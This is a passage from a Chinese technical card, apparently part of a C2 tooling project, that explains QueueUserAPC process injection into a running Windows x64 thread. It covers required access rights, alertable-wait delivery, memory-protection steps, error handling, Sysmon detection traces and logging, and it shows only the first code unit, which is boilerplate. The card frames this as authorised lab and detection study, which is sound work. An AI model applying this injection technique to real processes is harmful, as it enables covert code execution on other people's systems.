# QueueUserAPC 注入（R-C2X-17）
语言/运行时：C++17（MSVC x64） ｜ 平台与架构：Windows 10/11 x64（AMD64，要求注入端与目标同架构） ｜ 依赖与版本：Windows SDK 10.0.22621、`kernel32.lib`、MSVC 19.3x（VS 2022 17.x 工具集） ｜ 前提与权限：仅已授权的隔离靶场或自有自建测试进程；目标须存在处于可告警等待的线程；`OpenProcess` 需 `PROCESS_QUERY_LIMITED_INFORMATION`、`PROCESS_VM_OPERATION`、`PROCESS_VM_WRITE`（合计 `0x1028`），`OpenThread` 需 `THREAD_SET_CONTEXT`（可选探测与等待另加 `THREAD_GET_CONTEXT`、`THREAD_QUERY_INFORMATION`、`SYNCHRONIZE`）；目标非 PPL/受保护进程 ｜ 动作：`OpenProcess` → 系统关键进程拒绝与位数校验 → `OpenThread(THREAD_SET_CONTEXT)` → `VirtualAllocEx` → `WriteProcessMemory` → 可选 `VirtualProtectEx` + `FlushInstructionCache` → `QueueUserAPC` → 等待/状态判读与可告警性提示 → 句柄与远程内存清理（成功时有意保留远程页） ｜ 占位符：`<TARGET_PID>`、`<TID>`、`<SHELLCODE_FILE>`、`<LOG_LEVEL>`（D02 公共日志级别）、`<CONFIG_FILE>`（D02 配置入口） ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-17 的完整可编译 C++17 单文件实现，源码保存为 `QueueUserAPC注入.cpp`（UTF-8 无 BOM）。程序从 `<SHELLCODE_FILE>` 读取自备无害测试桩，向 `<TARGET_PID>` 指定进程中的 `<TID>` 线程排入一条用户态 APC，使该线程在随后进入可告警等待（alertable wait）时执行桩代码。调用链只做一次跨进程内存分配与写入，不创建远程线程、不改写线程上下文、不恢复挂起线程。

配置注入、JSON Lines 日志与退出码遵循 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符按 `命令行参数 > CSKF_* 环境变量 > JSON 配置文件字段 > 编译期默认宏` 合并，日志写到 `stderr`，退出码取 `0`–`4`，错误短码取 D02 第 5.2 节取值。卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md) 的「代码卡」一节，注释按 [写作规范](../../../../../项目文档/写作规范.md)。`<TID>` 为 R-C2X-17 清单行指定的卡级占位符，按 D02 第 2.1 节四层规则实现，尚未登记进 D02 第 2 节固定占位符表（写卡时回填）。

安全边界与前提：

- 仅在已授权的隔离靶场、自有测试虚拟机或自有自建测试进程上运行；不注入系统关键进程（`System`/PID 4、`smss.exe`、`csrss.exe`、`wininit.exe`、`services.exe`、`lsass.exe`、`winlogon.exe`、`svchost.exe`、`fontdrvhost.exe`、`sihost.exe`）、不注入他人设备或生产主机；不写真实 C2 地址、凭据、密钥与真实恶意 shellcode；`<SHELLCODE_FILE>` 只放自备无害测试桩。
- 目标进程必须存在会进入可告警等待的线程，例如自建靶进程里周期性调用 `SleepEx(..., TRUE)`、`WaitForSingleObjectEx(..., TRUE)`、`WaitForMultipleObjectsEx(..., TRUE)`、`MsgWaitForMultipleObjectsEx(..., TRUE)` 或 `SignalObjectAndWait` 的线程，或在循环里调用 `NtTestAlert`。目标线程若处于普通用户代码或非可告警等待，`QueueUserAPC` 仍会成功入队但不会执行。
- 位数与架构：本程序强制 x64 构建（`static_assert(sizeof(void*) == 8)`），并用 `IsWow64Process2` 校验注入端与目标的有效机器类型均为 `IMAGE_FILE_MACHINE_AMD64`(`0x8664`)；WOW64/32 位目标或跨架构排队在分配内存前退出 3（`E_VERIFY`）。Microsoft 官方 [QueueUserAPC 文档](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-queueuserapc) 明确不推荐跨进程排队 APC，且 64→32 位排队会导致地址错误与崩溃；本卡只在同架构隔离靶场用于机制观察。
- shellcode 约定：x64 位置无关代码；APC 例程由 `ntdll!KiUserApcDispatcher` 调用，Windows x64 调用约定下 `rcx` = `dwData`（本卡传入远程分配基址），返回地址为 `KiUserApcDispatcher` 内部。与远程线程不同，APC 例程正常 `ret` 后目标线程会恢复原来的等待/执行流程（原等待函数返回 `WAIT_IO_COMPLETION`=`0x80`），不会结束线程；因此自备桩应只做无害标记并返回（例如 `31 C0 C3`，`xor eax,eax; ret`），不得调用 `ExitProcess` 或在未处理异常中破坏目标。
- 目标保护：PPL/受保护进程禁止普通进程以 `PROCESS_VM_WRITE`、`PROCESS_VM_OPERATION` 等权限打开；启用动态代码策略（ACG，`ProcessDynamicCodePolicy`）的进程不能生成动态代码，私有可执行页分配或保护变更会失败。本卡不做绕过。

## 调用链关键约定与易错点

### 权限与句柄

- `QueueUserAPC` 对线程句柄只要求 `THREAD_SET_CONTEXT`(`0x0010`)，不需要 `THREAD_SUSPEND_RESUME` 或 `THREAD_SET_CONTEXT` 之外的上下文写权限；但 `OpenThread` 返回成功只代表入队权限具备，不代表目标线程会执行 APC。
- 本卡进程句柄取 `PROCESS_QUERY_LIMITED_INFORMATION`(`0x1000`) | `PROCESS_VM_OPERATION`(`0x8`) | `PROCESS_VM_WRITE`(`0x20`) = `0x1028`，其中 `0x1000` 仅供 `QueryFullProcessImageNameW` 与 `IsWow64Process2` 做护栏校验；写入与保护变更复用 `0x8`/`0x20`。不请求 `PROCESS_CREATE_THREAD`(`0x2`)、`PROCESS_VM_READ`(`0x10`)、`PROCESS_ALL_ACCESS`，因此 Sysmon 10 的 `GrantedAccess` 为 `0x1028`（`0x28` 加上 `0x1000`），而非常见高掩码。
- 线程句柄按需扩展：`THREAD_SET_CONTEXT` | `THREAD_QUERY_LIMITED_INFORMATION`(`0x0800`) 为基础掩码 `0x0810`，用于入队并核验 `GetProcessIdOfThread` 确实属于 `<TARGET_PID>`；开启 `--probe-alertable` 时加 `THREAD_GET_CONTEXT`(`0x0008`) 与 `THREAD_QUERY_INFORMATION`(`0x0040`)；开启 `--wait-ms` 时加 `SYNCHRONIZE`(`0x00100000`) 以等待线程对象。
- 易错点：`OpenThread` 的 TID 属于进程而非全局唯一复用标识，若目标线程恰好退出且 TID 被其他进程复用，可能打开错误线程；本卡用 `GetProcessIdOfThread` 校验所属 PID，不一致即退出 3（`E_VERIFY`），仍不能排除校验后线程立即退出的竞态。

### 可告警等待与 APC 投递

- 用户态 APC 只在线程进入可告警等待时投递。官方 [Asynchronous Procedure Calls](https://learn.microsoft.com/en-us/windows/win32/sync/asynchronous-procedure-calls) 与 `QueueUserAPC` 文档列出的入口是 `SleepEx`、`SignalObjectAndWait`、`MsgWaitForMultipleObjectsEx`、`WaitForMultipleObjectsEx`、`WaitForSingleObjectEx`（`bAlertable=TRUE`）；`NtTestAlert` 可主动检查并派发已排队的用户态 APC。普通 `Sleep`、`WaitForSingleObject`、`WaitForMultipleObjects` 不带告警标志，不会派发 APC。
- 队列顺序：每个线程有独立 APC 队列，用户态 APC 按先进先出（FIFO）顺序投递，全部待投递 APC 处理完后原等待函数才返回 `WAIT_IO_COMPLETION`。因此同一线程若已有其他用户 APC（如 `ReadFileEx`/`SetWaitableTimer` 完成回调），本卡排入的 APC 需等前面的完成；在 APC 例程内再次进入可告警等待会递归派发队列，可能导致栈溢出。
- 时机与丢失：若等待在 APC 入队前已满足，APC 仍留在队列，直到线程下一次进入可告警等待才会执行；若线程被 `ExitThread` 或 `TerminateThread` 结束，队列中未投递的 APC 直接丢失；线程正在终止时调用 `QueueUserAPC` 会以 `ERROR_GEN_FAILURE`(`31`) 失败。
- 易错点：把 `QueueUserAPC` 返回值非 0 当成「已执行」。返回值只表示「已入队」，远程进程没有 APC 执行结果的回传通道；不可像 `CreateRemoteThread` 那样用 `WaitForSingleObject` 判断载荷是否跑完。本卡 `--wait-ms` 等待的是目标线程对象是否终止，最多只能提示线程退出或崩溃，不能证明 APC 已执行；`--probe-alertable` 以 `GetThreadContext` 采样 RIP 是否靠近可告警等待 API 入口，只是弱启发式提示，无法从 RIP 判断 `bAlertable` 是否为 `TRUE`，也不能替代真实观测。

### 内存写入与保护权限

- `VirtualAllocEx` 与 `WriteProcessMemory` 要求进程句柄具备 `PROCESS_VM_OPERATION` 与 `PROCESS_VM_WRITE`；`VirtualProtectEx` 与 `FlushInstructionCache` 要求 `PROCESS_VM_OPERATION`。写入区域必须整体可访问，否则 `WriteProcessMemory` 失败。
- 默认 `--mode rw-then-rx`：`VirtualAllocEx` 先申请 `PAGE_READWRITE`(`0x04`)，`WriteProcessMemory` 写完后 `VirtualProtectEx` 改为 `PAGE_EXECUTE_READ`(`0x20`) 并取回旧保护，再 `FlushInstructionCache`；`--mode rwx` 一次申请 `PAGE_EXECUTE_READWRITE`(`0x40`)，仅作基线对照，同样在写入后刷新指令缓存。两种模式都在目标进程内产生 `MEM_PRIVATE` + `MEM_COMMIT` 的匿名私有页，不产生模块加载（Sysmon 7）。
- 易错点：成功入队后**不能**立即 `VirtualFreeEx`。APC 是异步执行的，释放页会让后续投递时代码已不存在，目标线程触发访问冲突。本卡在 `QueueUserAPC` 成功后调用 `disarm()` 有意保留远程分配并记录 `cleanup.keep`，只在入队前的失败分支释放；释放由销毁测试进程或恢复快照完成。

### 失败分支判读

- `ERROR_ACCESS_DENIED`(`5`)：出现在 `OpenProcess`、`OpenThread`、`VirtualAllocEx`、`WriteProcessMemory`、`VirtualProtectEx`、`QueueUserAPC` 任一环节时统一归为退出 4（`E_PERM`）。常见原因是调用方完整性级别低于目标、未启用相应特权、目标为 PPL/受保护进程，或目标句柄的 DACL 未授予 `THREAD_SET_CONTEXT`。此时未入队，失败分支会释放已分配的远程页并关闭句柄。
- `ERROR_INVALID_HANDLE`(`6`) 出现在 `OpenThread`：TID 不存在或线程已退出，归为退出 1（`E_NOT_FOUND`）；`ERROR_INVALID_PARAMETER`(`87`) 出现在 `OpenProcess`：PID 0，归为退出 1（`E_ARG`）；`ERROR_GEN_FAILURE`(`31`) 出现在 `QueueUserAPC`：目标线程正在终止，归为退出 2（`E_INTERNAL`）。
- 目标线程永不进入可告警等待：配置与所有 Win32 调用均成功、日志停在 `apc.queued`（及可选的 `apc.wait_timeout`），目标侧无私有可执行页被取指、无异常、无行为变化。判读为「入队成功但未投递」，不是权限或分配错误，程序退出 0；应检查目标线程是否只调用非可告警等待，或改用确实会周期进入可告警等待的自建靶线程，而不是重试提高权限。`--probe-alertable` 的 `no_wait_api_near_rip` 只作排查线索，不能作为未投递的定论。
- 内核态等价调用 `NtQueueApcThread`/`NtQueueApcThreadEx` 返回 `NTSTATUS`（如 `STATUS_ACCESS_DENIED`=`0xC0000022`、`STATUS_INVALID_HANDLE`=`0xC0000008`）；本卡使用 Win32 `QueueUserAPC`，返回值是 `DWORD` 布尔量，错误用 `GetLastError` 读取，不直接处理 `NTSTATUS`。

### 与 Early Bird 及线程执行劫持的差别

| 项目 | 本卡（QueueUserAPC 注入） | Early Bird（R-C2X-18） | 线程执行劫持（R-C2X-148，T1055.003） |
| --- | --- | --- | --- |
| 目标线程的来源 | 已运行的既有线程，必须由调用方自行进入可告警等待 | 本卡调用方以 `CREATE_SUSPENDED` 新建进程，再 `ResumeThread` 主线程 | 挂起既有线程后读写寄存器上下文 |
| 执行触发点 | 目标线程后续进入可告警等待；`QueueUserAPC` 仅入队 | 线程启动初期由加载器分派初始 APC，在进程入口前执行，无需目标主动调用 `SleepEx` | `SetThreadContext` 改写 `Rip` 后 `ResumeThread` |
| 是否需要 `ResumeThread` | 否；对已运行线程无意义 | 是，`ResumeThread` 是触发条件之一 | 是，用于恢复改写后的上下文 |
| 关键权限 | `THREAD_SET_CONTEXT`；进程 `PROCESS_VM_OPERATION`/`PROCESS_VM_WRITE` | 同上，另需 `CREATE_SUSPENDED` 创建子进程 | `THREAD_GET_CONTEXT`/`THREAD_SET_CONTEXT`/`THREAD_SUSPEND_RESUME` |
| 上下文遥测 | 不写线程上下文，无 `NtSetContextThread`；可选只读 `GetThreadContext` 探测 | 不写线程上下文，但有 `NtResumeThread` 与挂起创建 | `NtSetContextThread` 是强信号 |
| Sysmon 8 | 不产生（未创建远程线程） | 不产生（未创建远程线程） | 不产生（未创建远程线程） |
| 可靠性 | 取决于目标是否进入可告警等待，单线程命中率低 | 时序确定，可在 EDR 完成用户态钩子前执行 | 依赖挂起窗口与栈/上下文对齐 |

## 配置、占位符与日志

占位符按 D02 第 2 节与四层注入规则，本卡只列用到的项；`<TID>` 是卡级扩展，默认值 `4321` 与 `<TARGET_PID>` 默认值 `1234` 一样仅作示意，运行前须用 `Get-Process -Id <TARGET_PID>` 与线程枚举确认自建靶进程及其中可告警线程的实际 ID：

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途 |
| --- | --- | --- | --- | --- | --- | --- |
| `<TARGET_PID>` | uint32，D02 默认 `1234`；避开 PID 0/4 | `target_pid` | `CSKF_TARGET_PID` | `CSKF_TARGET_PID_DEFAULT` | `--pid` | 目标自建测试进程 PID；0、4、当前进程 PID 或系统关键进程被拒绝 |
| `<TID>` | uint32，卡级默认 `4321`；卡级扩展，D02 表写卡时回填 | `tid` | `CSKF_TID` | `CSKF_TID_DEFAULT` | `--tid` | 目标进程内可告警线程 ID；0、当前线程 ID 及不属于 `<TARGET_PID>` 的 TID 被拒绝 |
| `<SHELLCODE_FILE>` | path，D02 默认 `./payload/shellcode.bin`；原始字节 1 B–16 MiB，路径 ≤260 字符 | `shellcode_file` | `CSKF_SHELLCODE_FILE` | `CSKF_SHELLCODE_FILE_DEFAULT` | `--shellcode` | 自备无害测试桩文件；读入前校验长度与读取字节数 |
| `<LOG_LEVEL>` | enum，D02 默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | 日志过滤级别，低于该级别的日志不写 |
| `<CONFIG_FILE>` | path，D02 默认 `./cskf.json`；入口 `--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT` | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB，UTF-8 无 BOM，顶层须为对象，显式指定但不存在退出 1 |

本卡自有的程序选项（不是 D02 占位符，只从命令行读取）：`--mode rwx|rw-then-rx`（默认 `rw-then-rx`）、`--wait-ms 0..600000`（默认 `0`，仅等待目标线程对象是否终止，不等待 APC 执行）、`--probe-alertable`（对目标线程做只读 RIP 启发式提示，会额外请求 `THREAD_GET_CONTEXT`/`THREAD_QUERY_INFORMATION`）、`--selftest`（只校验配置、桩文件与日志格式，不打开进程或线程）、`--help`（打印用法退出 0）。命令行用 `wmain` 接收宽字符参数，经 `WideCharToMultiByte(CP_UTF8, ...)` 转成 UTF-8，非 ASCII 路径无需依赖 JSON 转义。

隔离靶场用的 `cskf.json` 示例（仅本卡四个字段）：

```json
{
  "target_pid": 1234,
  "tid": 4321,
  "shellcode_file": "./payload/shellcode.bin",
  "log_level": "INFO"
}
```
条件：仅在隔离靶场的临时目录使用；`target_pid` 与 `tid` 换成自建靶进程及其可告警线程的实际值，`shellcode_file` 指向自备无害测试桩；不含真实令牌、凭据与主机信息，测试后删除，不提交入库。
检测/噪声：读取本文件不产生目标侧改动；配置内容不写入日志（`msg` 只含 PID、TID、模式、超时、日志级别与桩路径），未知字段忽略并只记一次计数告警，不打印字段值。

四层注入示例（只在隔离靶场当前会话临时设置，不写入用户级或系统级环境变量）：`CSKF_TARGET_PID=1234`、`CSKF_TID=4321`、`CSKF_SHELLCODE_FILE=C:\CSKF\lab\stub.bin`、`CSKF_LOG_LEVEL=DEBUG`（PowerShell 用 `$env:CSKF_TID='4321'`，Bash 用 `export CSKF_TID=4321`）；编译宏示例 `cl ... /DCSKF_TARGET_PID_DEFAULT=\"1234\" /DCSKF_TID_DEFAULT=\"4321\" /DCSKF_SHELLCODE_FILE_DEFAULT=\"C:\\CSKF\\lab\\stub.bin\" /DCSKF_LOG_LEVEL_DEFAULT=\"INFO\"`。优先级示例：`--pid 4321` 覆盖 `CSKF_TARGET_PID=1234`，后者覆盖 JSON 的 `target_pid` 与宏默认值；`CSKF_TID=abc` 退出 3（`E_VERIFY`），`--tid abc` 退出 1（`E_ARG`）。

日志字段按 D02 第 4 节，JSON Lines 写到 `stderr`，UTF-8 无 BOM，行尾 `\n`，每行一个完整 JSON 对象，单条 ≤4 KiB：

| 字段 | 类型与约束 | 本卡取值 |
| --- | --- | --- |
| `ts` | string，RFC 3339 UTC 毫秒，带 `Z` | `GetSystemTime` 生成，例如 `2026-12-22T08:00:00.123Z` |
| `level` | enum `DEBUG`、`INFO`、`WARN`、`ERROR` | 按 `<LOG_LEVEL>` 过滤 |
| `component` | string，小写 `[a-z0-9_-]` | 固定 `apcinject` |
| `event` | string，小写点分 `[a-z0-9_.-]` | 见下方事件名清单 |
| `session_id` | string，16 位小写十六进制或 `""` | 固定 `""`（无 C2 会话） |
| `task_id` | string，16 位小写十六进制或 `""` | 固定 `""`（无任务上下文） |
| `rc` | integer，`0`–`4` | 本条事件的结果码，成功为 `0` |
| `msg` | string，单行 ≤256 字符 | 不含换行，不含载荷字节与凭据 |
| `err` | string，可选 | 错误短码加 Win32 错误号，如 `E_PERM: OpenProcess failed (ERROR_ACCESS_DENIED(5))` |
| `bytes` | integer，可选 | 仅 `payload.loaded` 写桩文件字节数、`write.ok` 写实际写入字节数 |
| `duration_ms` | integer，可选 | D02 可选字段，本卡不写入，按约定省略 |

事件名：`config.load`、`config.loaded`、`config.unknown`、`payload.load`、`payload.loaded`、`fatal`、`selftest.begin`、`selftest.log`、`selftest.ok`、`openprocess.ok`、`openprocess.fail`、`guard.critical`、`arch.ok`、`arch.fail`、`openthread.ok`、`openthread.fail`、`thread.pid_mismatch`、`thread.probe`、`alloc.ok`、`alloc.fail`、`write.ok`、`write.fail`、`protect.ok`、`protect.skip`、`protect.fail`、`flush.ok`、`flush.warn`、`apc.queued`、`apc.queue_fail`、`apc.wait_timeout`、`apc.wait_failed`、`thread.exited`、`cleanup.freed`、`cleanup.fail`、`cleanup.keep`。一条虚构的 `rw-then-rx` 自检与入队流程日志（时间戳、PID、TID 与地址为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-22T08:00:00.123Z","level":"INFO","component":"apcinject","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: pid=1234 tid=4321 mode=rw-then-rx wait_ms=0 log_level=INFO payload=./payload/shellcode.bin"}
{"ts":"2026-12-22T08:00:00.140Z","level":"INFO","component":"apcinject","event":"payload.loaded","session_id":"","task_id":"","rc":0,"msg":"shellcode loaded: 3 bytes","bytes":3,"duration_ms":1}
{"ts":"2026-12-22T08:00:00.160Z","level":"INFO","component":"apcinject","event":"openprocess.ok","session_id":"","task_id":"","rc":0,"msg":"target process opened: pid=1234 image=lab-target.exe granted=0x1028"}
{"ts":"2026-12-22T08:00:00.165Z","level":"INFO","component":"apcinject","event":"arch.ok","session_id":"","task_id":"","rc":0,"msg":"architecture matched: self=0x8664 target=0x8664"}
{"ts":"2026-12-22T08:00:00.168Z","level":"INFO","component":"apcinject","event":"openthread.ok","session_id":"","task_id":"","rc":0,"msg":"target thread opened: tid=4321 access=0x810"}
{"ts":"2026-12-22T08:00:00.170Z","level":"INFO","component":"apcinject","event":"alloc.ok","session_id":"","task_id":"","rc":0,"msg":"remote memory allocated: base=0x1F0000 protect=PAGE_READWRITE (0x04) size=3"}
{"ts":"2026-12-22T08:00:00.175Z","level":"INFO","component":"apcinject","event":"protect.ok","session_id":"","task_id":"","rc":0,"msg":"remote protection changed: old=0x4 new=0x20 (PAGE_EXECUTE_READ)"}
{"ts":"2026-12-22T08:00:00.180Z","level":"INFO","component":"apcinject","event":"apc.queued","session_id":"","task_id":"","rc":0,"msg":"user APC queued: tid=4321 routine=0x1F0000 dwData=0x1F0000 (queued, not executed)"}
{"ts":"2026-12-22T08:00:00.182Z","level":"WARN","component":"apcinject","event":"cleanup.keep","session_id":"","task_id":"","rc":0,"msg":"remote allocation intentionally retained until APC delivery; terminate test target to reclaim"}
```
条件：仅在已授权隔离靶场运行；日志写到 `stderr`，需要留存时由调用方重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；可用 `jq -c .` 校验每行。
检测/噪声：日志是本程序自产记录，不是系统遥测；不含 shellcode 内容与凭据，但 `msg` 含 PID、TID、目标映像名、桩路径与远程地址，属于本机操作留痕。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `QueueUserAPC` 入队成功并完成清理分支判断；`--help`；`--selftest` 成功；`--wait-ms` 等待超时但入队已成功 |
| 1 | `E_ARG` | 未知参数或缺值、`--pid`/`--tid` 非十进制或越界、PID 0/4/当前进程、TID 0/当前线程、关键进程护栏拒绝、`--mode` 非法、`--wait-ms` 越界、路径为空或超 260 字符、非法 `log_level`、显式配置不存在或不可读、命令行或宏中的数字格式错误 |
| 1 | `E_NOT_FOUND` | `<SHELLCODE_FILE>` 不存在；`OpenThread` 返回 `ERROR_INVALID_HANDLE`（TID 不存在或线程已退出） |
| 2 | `E_INTERNAL` | 桩读取 I/O 错误；`OpenProcess`（非权限/非无效参数）、`IsWow64Process2`、`OpenThread`（非权限/非句柄错误）、`GetProcessIdOfThread`、`VirtualAllocEx`、`WriteProcessMemory`、`VirtualProtectEx`、`QueueUserAPC`（含 `ERROR_GEN_FAILURE(31)`）、`VirtualFreeEx` 的非权限错误；意外异常 |
| 3 | `E_JSON` | JSON 配置为空、超过 1 MiB、带 UTF-8 BOM、非 UTF-8、语法错误、重复键、顶层不是对象、对象结束后有多余内容 |
| 3 | `E_VERIFY` | 环境变量 `CSKF_TARGET_PID`/`CSKF_TID` 非十进制；JSON 字段类型不符；注入端或目标非 AMD64；shellcode 为空或超过 16 MiB；`WriteProcessMemory` 短写；`GetProcessIdOfThread` 与 `<TARGET_PID>` 不一致 |
| 4 | `E_PERM` | `OpenProcess`、`OpenThread`、`VirtualAllocEx`、`WriteProcessMemory`、`VirtualProtectEx`、`QueueUserAPC` 返回 `ERROR_ACCESS_DENIED`；桩文件或默认配置读取被拒 |

## 代码单元

代码单元按职责分为 10 段，同属单个可编译文件 `QueueUserAPC注入.cpp`（UTF-8 无 BOM），只依赖 Windows SDK 的 `windows.h`、`wow64apiset.h` 与 `kernel32.lib`，不依赖卡内未给出的自定义头文件、脚本或二进制；各段按编号顺序拼接（去掉每块首行「第 n/10 段」标注注释）即为 `构建：` 命令处理的完整源码。注释逐段说明配置四层合并、严格 JSON 与 UTF-8 校验、护栏、每一步 Win32 调用的参数、返回码、失败分支与清理顺序。

条件：仅在已授权隔离靶场、自有测试虚拟机或自有测试进程使用；运行前用 `Get-Process -Id <TARGET_PID>` 确认目标是自建测试进程，确认 `<TID>` 是该进程内会周期性进入可告警等待的线程，确认 `<SHELLCODE_FILE>` 是自备无害桩（如 `31 C0 C3`）；不得对系统关键进程、第三方进程、生产主机或他人设备运行，不得把真实 C2 shellcode 放入 `<SHELLCODE_FILE>`。
检测/噪声：一次入队产生 `OpenProcess`（Sysmon 10，`GrantedAccess=0x1028`）、`OpenThread`（`THREAD_SET_CONTEXT`）、`VirtualAllocEx`/`WriteProcessMemory` 与可选 `VirtualProtectEx`，**不产生** Sysmon 8（无远程线程）与 Sysmon 7（无模块加载）；程序自身只读桩文件与写 `stderr` 日志；成功时远程私有可执行页有意保留至目标退出。具体观测见「对应检测观测」。
构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 QueueUserAPC注入.cpp kernel32.lib`（MSVC 19.3x，VS 2022 17.x x64 开发者命令提示符；Windows SDK 10.0.22621；输出 `QueueUserAPC注入.exe`，编译产物不提交；编译宏覆盖示例 `/DCSKF_TARGET_PID_DEFAULT=\"1234\" /DCSKF_TID_DEFAULT=\"4321\" /DCSKF_SHELLCODE_FILE_DEFAULT=\"C:\\CSKF\\lab\\stub.bin\"`）。

### 1. 文件头、包含、编译期默认值与句柄守卫

本段是编译单元的入口声明：给出调用链与安全边界说明，定义 5 个可由 `/D` 覆盖的编译期默认宏，并用 `static_assert` 在编译期锁定 x64；随后在匿名命名空间内声明配置/载荷规模上限、日志过滤级别与 RAII 句柄守卫 `HandleCloser`。输入为编译期宏与句柄值，输出为宏默认值、常量与自动关闭句柄的能力；不满足 x64 时编译失败，其余函数不在此段执行。

```cpp
// QueueUserAPC注入.cpp 第 1/10 段：文件头、包含、编译期默认值与句柄守卫
// 文件用途：R-C2X-17 完整可编译单元（C++17 / MSVC x64），向已运行目标线程排队用户态 APC。
// 调用链：OpenProcess(0x1028) → 关键进程护栏 → IsWow64Process2 位数校验 →
//   OpenThread(THREAD_SET_CONTEXT) → GetProcessIdOfThread 归属校验 →
//   [可选] GetThreadContext 可告警性弱提示 → VirtualAllocEx → WriteProcessMemory →
//   [rw-then-rx] VirtualProtectEx → FlushInstructionCache → QueueUserAPC →
//   [可选] WaitForSingleObject(hThread) 状态判读 → 失败释放 / 成功保留远程页
// 配置四层合并（D02）：CLI > CSKF_* > JSON > CSKF_*_DEFAULT；stderr JSON Lines；退出码 0–4。
// 安全边界：仅已授权隔离靶场/自有测试进程；不注入系统关键进程；<SHELLCODE_FILE> 只放自备
// 无害桩（如 31 C0 C3：xor eax,eax; ret）。APC 例程经 KiUserApcDispatcher 调用，
// rcx=dwData=远程基址；正常 ret 后目标线程恢复原流程（原等待返回 WAIT_IO_COMPLETION=0x80），
// 不结束线程；不得调用 ExitProcess，也不得在 APC 内再进入可告警等待（递归派发可能爆栈）。
// 头文件取舍：WIN32_LEAN_AND_MEAN 去掉 winsock 等无关声明，NOMINMAX 避免 windows.h 的
// min/max 宏干扰 std::min；<fcntl.h>/<io.h> 提供 _setmode 以固定 stderr 为二进制换行；
// 其余为标准库，不依赖卡外自定义头文件。
#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#include <windows.h>
#include <wow64apiset.h>
#include <fcntl.h>
#include <io.h>
#include <algorithm>
#include <cctype>
#include <cstdint>
#include <cstdio>
#include <exception>
#include <map>
#include <string>
#include <vector>

// 编译期默认值：D02 四层合并的最低层，写成 C 字符串字面量以便 cl /D 覆盖；
// 下列取值均为隔离靶场示意值，不是可部署的真实配置。每个宏仅在未由编译器定义时兜底。
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"                       // 默认配置入口，相对当前工作目录
#endif
#ifndef CSKF_TARGET_PID_DEFAULT
#define CSKF_TARGET_PID_DEFAULT "1234"                          // <TARGET_PID> 默认值，仅作示意
#endif
#ifndef CSKF_TID_DEFAULT
#define CSKF_TID_DEFAULT "4321"                                 // <TID> 默认值，卡级扩展占位符
#endif
#ifndef CSKF_SHELLCODE_FILE_DEFAULT
#define CSKF_SHELLCODE_FILE_DEFAULT "./payload/shellcode.bin"   // <SHELLCODE_FILE> 自备无害桩
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"                           // <LOG_LEVEL> 默认级别
#endif
// 跨进程用户 APC 的 64→32 位排队会造成地址错误与目标崩溃，编译期锁定 x64。
// static_assert 在编译阶段拦截 32 位构建，避免运行时才暴露位数不匹配。
static_assert(sizeof(void*) == 8, "requires x64 build: 64->32 QueueUserAPC is unsafe");

namespace {
// 全卡内部符号放入匿名命名空间，限制链接可见性，避免与其他翻译单元重名。
// 统一长度与规模上限：与 D02 约定一致，超限在读入阶段即拒绝，不进入后续调用链。
constexpr size_t kMaxCfg = 1024 * 1024;        // D02：配置 ≤1 MiB，防止配置被恶意放大
constexpr size_t kMaxPath = 260;               // D02：路径 ≤260 字符，对应 Win32 路径缓冲上限
constexpr uint64_t kMaxPayload = 16ULL << 20;  // D02：载荷 ≤16 MiB，拒绝空文件与超大桩
constexpr const char* kComp = "apcinject";     // 日志 component 固定值，便于按组件过滤
// 全局最低日志级别：DEBUG=0 INFO=1 WARN=2 ERROR=3；由 wmain 合并配置后设置，默认 INFO(1)。
int g_min_level = 1;

// 句柄守卫：以 RAII 统一管理进程、线程、文件句柄，函数提前返回或异常栈展开时都会自动 CloseHandle。
// 仅接管有效句柄；INVALID_HANDLE_VALUE 与 nullptr 不关闭，移动后源对象置空防止重复关闭。
struct HandleCloser {
    HANDLE h = nullptr;                         // 被托管的原生句柄，默认空表示未持有
    HandleCloser() = default;                   // 默认构造不持有任何句柄
    explicit HandleCloser(HANDLE x) : h(x) {}   // 接管调用方交出的句柄所有权
    // 析构时关闭仍持有的句柄；CloseHandle 的失败无法在析构中补救，故忽略返回值
    ~HandleCloser() { if (h && h != INVALID_HANDLE_VALUE) CloseHandle(h); }
    // 禁止拷贝，防止两个守卫重复关闭同一句柄
    HandleCloser(const HandleCloser&) = delete;
    HandleCloser& operator=(const HandleCloser&) = delete;
    // 移动构造：转移所有权并把源置空，保证只有一处负责关闭
    HandleCloser(HandleCloser&& o) noexcept : h(o.h) { o.h = nullptr; }
    // 移动赋值：先释放自身旧句柄，再接管对方句柄并清空源，避免自赋值泄漏
    HandleCloser& operator=(HandleCloser&& o) noexcept {
        if (this != &o) { if (h && h != INVALID_HANDLE_VALUE) CloseHandle(h); h = o.h; o.h = nullptr; }
        return *this;
    }
    // 取出原始句柄供 Win32 API 使用，守卫仍保留所有权
    HANDLE get() const { return h; }
    // 布尔转换：句柄非空且不是 INVALID_HANDLE_VALUE 时表示打开成功
    explicit operator bool() const { return h != nullptr && h != INVALID_HANDLE_VALUE; }
};
```
条件：见卡头前提；本段仅声明编译期宏默认值、常量与句柄守卫，无运行期外部输入；需 x64 工具链（`static_assert` 在 32 位构建时编译失败）。
检测/噪声：无独立行为，随主流程（注入主流程）触发。

### 2. UTF-16/UTF-8 转换、UTF-8 校验与十六进制格式化

